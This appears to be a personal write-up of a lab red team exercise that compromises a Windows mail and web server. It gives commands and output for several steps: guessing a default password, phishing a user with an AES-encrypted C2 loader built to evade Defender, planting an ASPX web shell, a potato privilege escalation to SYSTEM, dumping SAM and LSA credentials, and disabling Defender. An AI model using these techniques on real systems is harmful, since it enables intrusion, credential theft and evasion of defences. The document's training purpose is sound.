# Objective
You are tasked with conducting a small red team operation on a Mail and Web Windows Server. The objective is to gain system access and extract any sensitive information that a threat actor could potentially use.

Here are some of the rules of engagement:

1. The mail component is equipped with an anti-bruteforce mechanism. Do not get locked out as this will trip up an alert and the operation is over.
2. Defender is on and up-to-date

# Enumeration
## Open ports
```python
❯❯❯ nmap -p- --min-rate=1000 -sT -Pn 10.1.28.11 -vv

Completed Connect Scan at 17:14, 66.55s elapsed (65535 total ports)
Nmap scan report for 10.1.28.11
Host is up, received user-set (0.093s latency).
Scanned at 2026-12-27 17:13:19 GMT for 66s
Not shown: 65516 closed tcp ports (conn-refused)
PORT      STATE SERVICE       REASON
25/tcp    open  smtp          syn-ack
80/tcp    open  http          syn-ack
110/tcp   open  pop3          syn-ack
135/tcp   open  msrpc         syn-ack
139/tcp   open  netbios-ssn   syn-ack
143/tcp   open  imap          syn-ack
445/tcp   open  microsoft-ds  syn-ack
587/tcp   open  submission    syn-ack
3389/tcp  open  ms-wbt-server syn-ack
5985/tcp  open  wsman         syn-ack
47001/tcp open  winrm         syn-ack
49664/tcp open  unknown       syn-ack
49665/tcp open  unknown       syn-ack
49666/tcp open  unknown       syn-ack
49667/tcp open  unknown       syn-ack
49668/tcp open  unknown       syn-ack
49669/tcp open  unknown       syn-ack
49674/tcp open  unknown       syn-ack
49675/tcp open  unknown       syn-ack

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 67.09 seconds
```

## Nmap
```python
❯❯❯ nmap -p 25,80,110,135,139,143,445,587,3389,5985 -A --min-rate=1000 -sT -Pn 10.1.28.11                                          
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-27 17:15 +0000
Nmap scan report for 10.1.28.11
Host is up (0.094s latency).

PORT     STATE SERVICE       VERSION
25/tcp   open  smtp          hMailServer smtpd
| smtp-commands: winserver01.hs, SIZE 20480000, AUTH LOGIN PLAIN, HELP
|_ 211 DATA HELO EHLO MAIL NOOP QUIT RCPT RSET SAML TURN VRFY
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
| http-methods: 
|_  Potentially risky methods: TRACE
110/tcp  open  pop3          hMailServer pop3d
|_pop3-capabilities: TOP UIDL USER
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
143/tcp  open  imap          hMailServer imapd
|_imap-capabilities: IMAP4 ACL QUOTA completed CAPABILITY OK SORT CHILDREN IDLE RIGHTS=texkA0001 NAMESPACE IMAP4rev1
445/tcp  open  microsoft-ds?
587/tcp  open  smtp          hMailServer smtpd
| smtp-commands: winserver01.hs, SIZE 20480000, AUTH LOGIN PLAIN, HELP
|_ 211 DATA HELO EHLO MAIL NOOP QUIT RCPT RSET SAML TURN VRFY
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=Winserver01
| Not valid before: 2026-12-26T17:09:58
|_Not valid after:  2027-06-27T17:09:58
|_ssl-date: 2026-12-27T17:16:26+00:00; 0s from scanner time.
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: Microsoft Windows Server 2016 (94%), Microsoft Windows Server 2022 (93%), Microsoft Windows 11 24H2 - 25H2 (93%), Microsoft Windows Server 2012 R2 (91%), Microsoft Windows 10 1703 or Windows 11 21H2 - 23H2 (90%), Microsoft Windows 11 24H2 (89%), Microsoft Windows Server 2019 (89%), Microsoft Windows Server 2012 (88%), Microsoft Windows 10 1703 (87%), Microsoft Windows Server 2012 Data Center (87%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 3 hops
Service Info: Host: winserver01.hs; OS: Windows; CPE: cpe:/o:microsoft:windows
```

# SMB (445)

Null auth is disabled!

The guest account is enabled, i can use this to enuemrate

```python
❯❯❯ nxc smb winserver01.hs -u 'Guest' -p '' --shares
SMB         10.1.28.11      445    WINSERVER01      [*] Windows Server 2022 Build 20348 x64 (name:WINSERVER01) (domain:Winserver01) (signing:False) (SMBv1:False)
SMB         10.1.28.11      445    WINSERVER01      [+] Winserver01\Guest: 
SMB         10.1.28.11      445    WINSERVER01      [*] Enumerated shares
SMB         10.1.28.11      445    WINSERVER01      Share           Permissions     Type       Remark
SMB         10.1.28.11      445    WINSERVER01      -----           -----------     ----       ------
SMB         10.1.28.11      445    WINSERVER01      ADMIN$                          DISKTREE   Remote Admin
SMB         10.1.28.11      445    WINSERVER01      C$                              DISKTREE   Default share
SMB         10.1.28.11      445    WINSERVER01      docs            READ            DISKTREE   
SMB         10.1.28.11      445    WINSERVER01      IPC$            READ            IPC        Remote IPC
```

I have read on `docs` and `IPC$`

```python
❯❯❯ nxc smb winserver01.hs -u 'Guest' -p '' --rid-brute 20000 | grep SidTypeUser | cut -d '\' -f 2 | cut -d ' ' -f 1 | tee users.txt
Administrator
Guest
DefaultAccount
WDAGUtilityAccount
alfonso
roger
```

Ill also grab all the users using `--rid-brute`

# `docs` share

```python
❯❯❯ smbclient //winserver01.hs/docs -U 'Guest'%''                           
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sun Oct 12 16:22:48 2025
  ..                                DHS        0  Sun Oct 12 22:11:59 2025
  mail_doc.pdf                        A     1517  Sun Oct 12 16:20:03 2025
  old_user_setup_doc.pdf              A     5185  Sun Oct 12 16:22:48 2025

		7863807 blocks of size 4096. 1951755 blocks available
smb: \> 
```

There is two .pdf files here

![720](Pasted%20image%2020261227172420.png)

Mention of an exe

![736](Pasted%20image%2020261227172455.png)

Found a default password

# Compromising `roger`

```python
❯❯❯ nxc smb winserver01.hs -u 'roger' -p 'NewUser2025!'
SMB         10.1.28.11      445    WINSERVER01      [*] Windows Server 2022 Build 20348 x64 (name:WINSERVER01) (domain:Winserver01) (signing:False) (SMBv1:False)
SMB         10.1.28.11      445    WINSERVER01      [+] Winserver01\roger:NewUser2025! 
```

So the password used in the pdf wasnt correct but simply changing the year allows me to auth as `roger`

Now that i have compromised this user i think the next step is to maybe send a malicious exe to `alfonso`

# Compromising `alfonso`

So since windows defender is enabled, ill pull out my c2 framework of choice, adaptix!

![](Pasted%20image%2020261227173358.png)

Ill start by making a listener on port 443 in adaptix

Then ill generate my shellcode from this listener

https://github.com/TeneBrae93/kairos_evader

Now i have the shellcode ill use this tool to pack the shellcode into an exe then AES encrypt it to bypass signature detections

This tool should work as its made more recently than the labs release 

```python
❯❯❯ python3 kairos_evader.py --payload ../http.x64.bin --exe updater.exe   

Kairos Evader - AES-256 Encrypted Shellcode Loader
Author: Tyler Ramsbey
https://kairos-sec.com

  [*] Shellcode size: 84,479 bytes
  [*] Encrypted size: 84,480 bytes
  [*] AES-256 Key:    a5794d34acaab96e1cbd025b6ae88e38f5df4b81b5c9dad224d55863824b43f1
  [*] IV:             10cb43c2e5a87ad5e02da8d39f530797
  [*] Converting encrypted payload to object file...
  [*] Compiling updater.exe (EXE)...

  [+] Success! Built updater.exe (217,133 bytes)
  [+] Format: EXE
  [+] Architecture: x64
  [+] Subsystem: windows (no console)
  [+] Unique binary — rebuild anytime for a fresh signature
```

Ill setup a virtual environment then install the requirements and run the tool to get the exe

```python
❯❯❯ sendEmail -f roger@winserver01.hs -t alfonso@winserver01.hs -u 'Expected EXE' -m 'Here is the EXE you wanted' -a updater.exe -s winserver01.hs:25 -xu roger@winserver01.hs -xp 'NewUser2025!'
Dec 27 17:42:58 localhost sendEmail[58652]: Email was sent successfully!
```

Ill send the email

![](Pasted%20image%2020261227174339.png)

Then i get a beacon

```python
[27/12 17:44:22] ethan [38943cf5] beacon > getuid
[27/12 17:44:22] [*] Task: get username of current token
[27/12 17:44:26] [*] Agent called server, sent [12 bytes]
[27/12 17:44:26] [+] You are 'WINSERVER01\alfonso'

+--- Task [38943cf5] closed ----------------------------------------------------------+
```

# Enumeration as `alfonso` through beacon

```python
+--- Task [99ae6ad3] closed ----------------------------------------------------------+

[27/12 17:50:29] ethan [edb636f7] beacon > ls
[27/12 17:50:29] [*] Task: list files
[27/12 17:50:34] [*] Agent called server, sent [18 bytes]
[27/12 17:50:34] [+] Listing 'C:\Users\alfonso\Desktop'
 Type     Size           Last Modified         Name
 ----     ---------      ----------------      ----
          0.28 Kb        12/10/2025 21:22      desktop.ini
          0.51 Kb        21/06/2016 15:36      EC2 Feedback.website
          0.54 Kb        21/06/2016 15:36      EC2 Microsoft Windows Guide.website
          1.57 Kb        12/10/2025 21:23      merger_info.pdf
          2.25 Kb        12/10/2025 21:22      Microsoft Edge.lnk

+--- Task [edb636f7] closed ----------------------------------------------------------+
```

There is a pdf on this users desktop

This file contains the answer to the first question on the lab page but nothing more

```python
+--- Task [a92a325b] closed ----------------------------------------------------------+
[27/12 17:56:18] [+] Listing 'C:\Users\alfonso\Documents'
 Type     Size           Last Modified         Name
 ----     ---------      ----------------      ----
 dir                     12/10/2025 21:21      My Music
 dir                     12/10/2025 21:21      My Pictures
 dir                     12/10/2025 21:21      My Videos
          2.37 Kb        12/10/2025 22:16      Database.kdbx
          0.39 Kb        12/10/2025 21:22      desktop.ini
          0.13 Kb        12/10/2025 21:24      mail.ps1

+--- Task [c3dfa557] closed ----------------------------------------------------------+
```

In documents there is a `.kdbx` file and a powershell script

```python
+--- Task [c3dfa557] closed ----------------------------------------------------------+

[27/12 17:57:25] ethan [df939dce] beacon > cat mail.ps1
[27/12 17:57:25] [*] Task: read file
[27/12 17:57:31] [*] Agent called server, sent [25 bytes]
[27/12 17:57:31] [+] 'mail.ps1' file content:
while ($true) {
    # Place your commands or actions here
    cd C:\Windows\Tasks\mail\; .\mail.exe
    Start-Sleep -Seconds 60
}

+--- Task [df939dce] closed ----------------------------------------------------------+
```

The script is not that interesting

But ill download the keepass database

```python
❯❯❯ keepass2john Database.kdbx | tee keepass.hash
Database:$keepass$*4*600000*c9d9f39a*0*0*0*d19640b80d6b75b4e457adea81686d49c1c82b30a2b1ba9af5caee2f066587f9*ca993024ecf578874f0f7d20411c7e4b4b1e96b67ac5752b0a6168ea183a96d8*03d9a29a67fb4bb500000400021000000031c1f2e6bf714350be5805216afc5aff0304000000010000000420000000d19640b80d6b75b4e457adea81686d49c1c82b30a2b1ba9af5caee2f066587f90b5d00000000014205000000245555494410000000c9d9f39a628a4460bf740d08c18a4fea05010000005208000000c02709000000000042010000005320000000ca993024ecf578874f0f7d20411c7e4b4b1e96b67ac5752b0a6168ea183a96d80007100000008bee0ee9fae2ee54293fc59a94273a8e00040000000d0a0d0a*e89dd3e096d42b482c376a3ca723c5a1465c2684492cecc538037a77f7e2a575
```

Ill use the john tool to generate a crackable hash for this database

But this hash does not crack

```python
+-------------------------------------------------------------------------------------+

[27/12 18:10:16] ethan [554a2a98] beacon > cacls C:/inetpub/wwwroot
[27/12 18:10:16] [*] BOF implementation: cacls
[27/12 18:10:18] [*] Agent called server, sent [9.00 Kb]
[27/12 18:10:18] [+] BOF output
C:\inetpub\wwwroot BUILTIN\Users:(CI)(OI)C
                   BUILTIN\IIS_IUSRS:(CI)(OI)R
                   NT SERVICE\TrustedInstaller:F
                   NT SERVICE\TrustedInstaller:(CI)(OI)(IO)(special access:)
                                          GENERIC_ALL

                   NT AUTHORITY\SYSTEM:F
                   NT AUTHORITY\SYSTEM:(CI)(OI)(IO)(special access:)
                                  GENERIC_ALL

                   BUILTIN\Administrators:F
                   BUILTIN\Administrators:(CI)(OI)(IO)(special access:)
                                     GENERIC_ALL

                   BUILTIN\Users:R
                   BUILTIN\Users:(CI)(OI)(IO)(special access:)
                            GENERIC_READ
                            GENERIC_EXECUTE

                   CREATOR OWNER:(CI)(OI)(IO)(special access:)
                             GENERIC_ALL
[27/12 18:10:18] [+] BOF finished

+--- Task [554a2a98] closed ----------------------------------------------------------+
```

I have write access to the web root, i should be able to write a .aspx shell here and get a web shell

# Planting web shell in web root

https://github.com/tennc/webshell/blob/master/fuzzdb-webshell/asp/cmd.aspx

Ill download this to my machine then upload it through the beacon

```python
+-------------------------------------------------------------------------------------+

[27/12 18:22:13] ethan [e60c4667] beacon > upload ~/hsm/evasive/cmd.aspx C:/inetpub/wwwroot/cmd.aspx
[27/12 18:22:13] [*] Task: upload file
[27/12 18:22:14] [*] Agent called server, sent [1.58 Kb]
[27/12 18:22:14] [+] File successfully uploaded

+--- Task [e60c4667] closed ----------------------------------------------------------+

[27/12 18:22:16] ethan [16f9df9d] beacon > ls
[27/12 18:22:16] [*] Task: list files
[27/12 18:22:20] [*] Agent called server, sent [18 bytes]
[27/12 18:22:20] [+] Listing 'C:\inetpub\wwwroot'
 Type     Size           Last Modified         Name
 ----     ---------      ----------------      ----
 dir                     12/10/2025 21:20      aspnet_client
          1.51 Kb        27/12/2026 18:22      cmd.aspx
          0.69 Kb        12/10/2025 21:20      iisstart.htm
          97.37 Kb       12/10/2025 21:20      iisstart.png

+--- Task [16f9df9d] closed ----------------------------------------------------------+
```

Now the file is uploaded

# Using the web shell to get a beacon as `IIS APPPOOL`

![](Pasted%20image%2020261227182327.png)

Now going to this in my browser i have a working shell

![](Pasted%20image%2020261227182357.png)

```python
+-------------------------------------------------------------------------------------+

[27/12 18:36:53] ethan [938219ad] beacon > cp C:/Windows/Tasks/mail/updater.exe C:/ProgramData/updater.exe
[27/12 18:36:53] [*] Task: copy file
[27/12 18:36:54] [*] Agent called server, sent [81 bytes]
[27/12 18:36:54] [+] File copied successfully

+--- Task [938219ad] closed ----------------------------------------------------------+
```

Using my beacon ill make a copy of the beacon payload since i am not sure if the user will have access to the `C:/Windows/Tasks/mail/` path

![](Pasted%20image%2020261227183834.png)

Then using the web shell ill execute it from the new path

![](Pasted%20image%2020261227183905.png)

![](Pasted%20image%2020261227183916.png)

I now have a beacon as the `iis apppool` user

And by default this user has SeImpersonate

```python
+--- Task [17eee15f] closed ----------------------------------------------------------+

[27/12 18:41:07] ethan [89771802] beacon > whoami
[27/12 18:41:07] [*] BOF implementation: whoami /all
[27/12 18:41:09] [*] Agent called server, sent [6.56 Kb]
[27/12 18:41:09] [+] BOF output

UserName		SID
====================== ====================================
IIS APPPOOL\DefaultAppPool	S-1-5-82-3006700770-424185619-1745488364-794895919-4004696415


GROUP INFORMATION                                 Type                     SID                                          Attributes               
================================================= ===================== ============================================= ==================================================
Mandatory Label\High Mandatory Level              Label                    S-1-16-12288                                  Mandatory group, Enabled by default, Enabled group, 
Everyone                                          Well-known group         S-1-1-0                                       Mandatory group, Enabled by default, Enabled group, 
BUILTIN\Users                                     Alias                    S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group, 
NT AUTHORITY\SERVICE                              Well-known group         S-1-5-6                                       Mandatory group, Enabled by default, Enabled group, 
CONSOLE LOGON                                     Well-known group         S-1-2-1                                       Mandatory group, Enabled by default, Enabled group, 
NT AUTHORITY\Authenticated Users                  Well-known group         S-1-5-11                                      Mandatory group, Enabled by default, Enabled group, 
NT AUTHORITY\This Organization                    Well-known group         S-1-5-15                                      Mandatory group, Enabled by default, Enabled group, 
BUILTIN\IIS_IUSRS                                 Alias                    S-1-5-32-568                                  Mandatory group, Enabled by default, Enabled group, 
LOCAL                                             Well-known group         S-1-2-0                                       Mandatory group, Enabled by default, Enabled group, 


Privilege Name                Description                                       State                         
============================= ================================================= ===========================
SeAssignPrimaryTokenPrivilege Replace a process level token                     Disabled                      
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process                Disabled                      
SeAuditPrivilege              Generate security audits                          Disabled                      
SeChangeNotifyPrivilege       Bypass traverse checking                          Enabled                       
SeImpersonatePrivilege        Impersonate a client after authentication         Enabled                       
SeCreateGlobalPrivilege       Create global objects                             Enabled                       
SeIncreaseWorkingSetPrivilege Increase a process working set                    Disabled
[27/12 18:41:09] [+] BOF finished

+--- Task [89771802] closed ----------------------------------------------------------+
```

So now i can just use my favorite potato attack

# Deadpotato leads to `SYSTEM`

https://github.com/lypd0/DeadPotato

I could try to use the built in potato BOFs in adaptix but i have not had a good experience with those in the past

The other option is to drop the file on disk and execute it on disk, which would require some obfuscation and an upload

```python
[27/12 19:54:20] ethan [60939333] beacon > execute-assembly ~/hsm/evasive/DeadPotato.exe -exe C:/ProgramData/updater.exe
[27/12 19:54:20] [*] Task: execute .NET assembly
[27/12 19:54:21] [*] Agent called server, sent [2.27 Mb]
```

So ill use `execute-assembly` to execute it in memory and ill just re run the updater i put on there earlier

![](Pasted%20image%2020261227195604.png)

And just as i thought this kills my IIS user beacon, this is because execute assembly, unlike cobalt strike, spawns the proccess (in this case deadpotato.exe) under the parent (in this case updater.exe) so it flags the deadpotato which also kills the updater process

```python
[27/12 19:58:35] ethan [af7d71fa] beacon > getuid
[27/12 19:58:35] [*] Task: get username of current token
[27/12 19:58:40] [*] Agent called server, sent [12 bytes]
[27/12 19:58:40] [+] You are 'NT AUTHORITY\SYSTEM' (elevated)

+--- Task [af7d71fa] closed ----------------------------------------------------------+
```

But my SYSTEM beacon remains alive

```python
+-------------------------------------------------------------------------------------+

[27/12 20:01:17] ethan [9a3fd615] beacon > lsadump_sam
[27/12 20:01:17] [*] BOF: lsadump::sam
[27/12 20:01:19] [*] Agent called server, sent [7.19 Kb]
[27/12 20:01:19] [+] BOF output

=== lsadump::sam ===
Syskey: e7083307e93d372584854070f734ae21
[*] SAM key AES: DataLen=32
SAMKey: a565bc17ea0967702ebd6e0b7e35f04e

Administrator:500:4366ec0f86e29be2a4a5e87a1ba922ec
Guest:501:<empty>
DefaultAccount:503:<empty>
WDAGUtilityAccount:504:d7da45674bae3a0476c0f64b67121f7d
alfonso:1000:f3c1fe6280bd6f3bd8bbe39491b97439
roger:1001:ac54562d17d839edab4495ae6d2e11eb

[+] 6 user(s)
[27/12 20:01:19] [+] BOF finished

+--- Task [9a3fd615] closed ----------------------------------------------------------+
```

And now i can just dump the SAM

```python
+--- Task [c0c187cb] closed ----------------------------------------------------------+

[27/12 20:06:42] ethan [287a7c78] beacon > powershell Set-MpPreference -DisableRealtimeMonitoring $true
[27/12 20:06:42] [*] Task: create new process
[27/12 20:06:43] [*] Agent called server, sent [132 bytes]
[27/12 20:06:43] [+] Program C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -c Set-MpPreference -DisableRealtimeMonitoring $true started with PID 784 (output - with output)
[27/12 20:06:50] [+] Job [287a7c78] finished

+--- Task [287a7c78] closed ----------------------------------------------------------+
```

I can also disable defender if i want!

```python
+--- Task [fc7f666c] closed ----------------------------------------------------------+

[27/12 20:20:01] ethan [b7406dfc] beacon > lsadump_secrets
[27/12 20:20:01] [*] BOF: lsadump::secrets
[27/12 20:20:01] [*] Agent called server, sent [10.03 Kb]
[27/12 20:20:01] [+] BOF output

Local name : WINSERVER01
SysKey : e7083307e93d372584854070f734ae21
Domain     : WINSERVER01
Domain name: WORKGROUP

Policy subsystem is : 1.18
LSA Key(s) : 1, default {ee50aed9-3216-c385-2a46-4f5475008629}
  [00] {ee50aed9-3216-c385-2a46-4f5475008629} 272b11cf14690b909534de9309ccd1aa7bbdab0d671ac13e7e150331b4eb0d35

Secret  : DefaultPassword

cur/text: D2RE6xBc2pBO

Secret  : DPAPI_SYSTEM

cur/hex : 010000007449717a610f1c7789a0877213aeab37833c647bdc28234342ad106e071b390a92cf9dd573f15f3f
    full: 7449717a610f1c7789a0877213aeab37833c647bdc28234342ad106e071b390a92cf9dd573f15f3f
    m/u : 7449717a610f1c7789a0877213aeab37833c647b / dc28234342ad106e071b390a92cf9dd573f15f3f
old/hex : 010000002f2c66e912b9647796dc00425ea0badec3e52b464558c409359d536bdd011554dbebd2b53d3cb7f5
    full: 2f2c66e912b9647796dc00425ea0badec3e52b464558c409359d536bdd011554dbebd2b53d3cb7f5
    m/u : 2f2c66e912b9647796dc00425ea0badec3e52b46 / 4558c409359d536bdd011554dbebd2b53d3cb7f5

Secret  : NL$KM

cur/hex : b696c77e178a0cdd8c39c20aa2912444a2e44dc2095946c07f95ea11cb7fcb72ec2e5a06011b26fe6da7880fa5e71fa596cde53fa0065ec1a501a1ce8c247695
    (Cached domain credentials key)
old/hex : b696c77e178a0cdd8c39c20aa2912444a2e44dc2095946c07f95ea11cb7fcb72ec2e5a06011b26fe6da7880fa5e71fa596cde53fa0065ec1a501a1ce8c247695
    (Cached domain credentials key)
[27/12 20:20:01] [+] BOF finished

+--- Task [b7406dfc] closed ----------------------------------------------------------+
```

I can also get the password for `alfonso`

```python
❯❯❯ nxc smb winserver01.hs -u 'Administrator' -H '4366ec0f86e29be2a4a5e87a1ba922ec' --lsa
SMB         10.1.28.11      445    WINSERVER01      [*] Windows Server 2022 Build 20348 x64 (name:WINSERVER01) (domain:Winserver01) (signing:False) (SMBv1:False)
SMB         10.1.28.11      445    WINSERVER01      [+] Winserver01\Administrator:4366ec0f86e29be2a4a5e87a1ba922ec (Pwn3d!)
SMB         10.1.28.11      445    WINSERVER01      [*] Dumping LSA secrets
SMB         10.1.28.11      445    WINSERVER01      WINSERVER01\alfonso:D2RE6xBc2pBO
SMB         10.1.28.11      445    WINSERVER01      dpapi_machinekey:7449717a610f1c7789a0877213aeab37833c647b
SMB         10.1.28.11      445    WINSERVER01      dpapi_userkey:dc28234342ad106e071b390a92cf9dd573f15f3f
SMB         10.1.28.11      445    WINSERVER01      [+] Dumped 2 LSA secrets to /home/kali/.nxc/logs/lsa/WINSERVER01_10.1.28.11_2026-12-27_202409.secrets and /home/kali/.nxc/logs/lsa/WINSERVER01_10.1.28.11_2026-12-27_202409.cached
```

Or with nxc

```python
❯❯❯ nxc smb winserver01.hs -u 'alfonso' -p 'D2RE6xBc2pBO'      
SMB         10.1.28.11      445    WINSERVER01      [*] Windows Server 2022 Build 20348 x64 (name:WINSERVER01) (domain:Winserver01) (signing:False) (SMBv1:False)
SMB         10.1.28.11      445    WINSERVER01      [+] Winserver01\alfonso:D2RE6xBc2pBO 
```

As seen here the stored cred is for alfonso

Now i need to answer the last question in the lab, to do this ill try to RDP as `alfonso`

![](Pasted%20image%2020261227202900.png)

And now i can answer the last question

So with that that is full system compromise, with a SYSTEM beacon







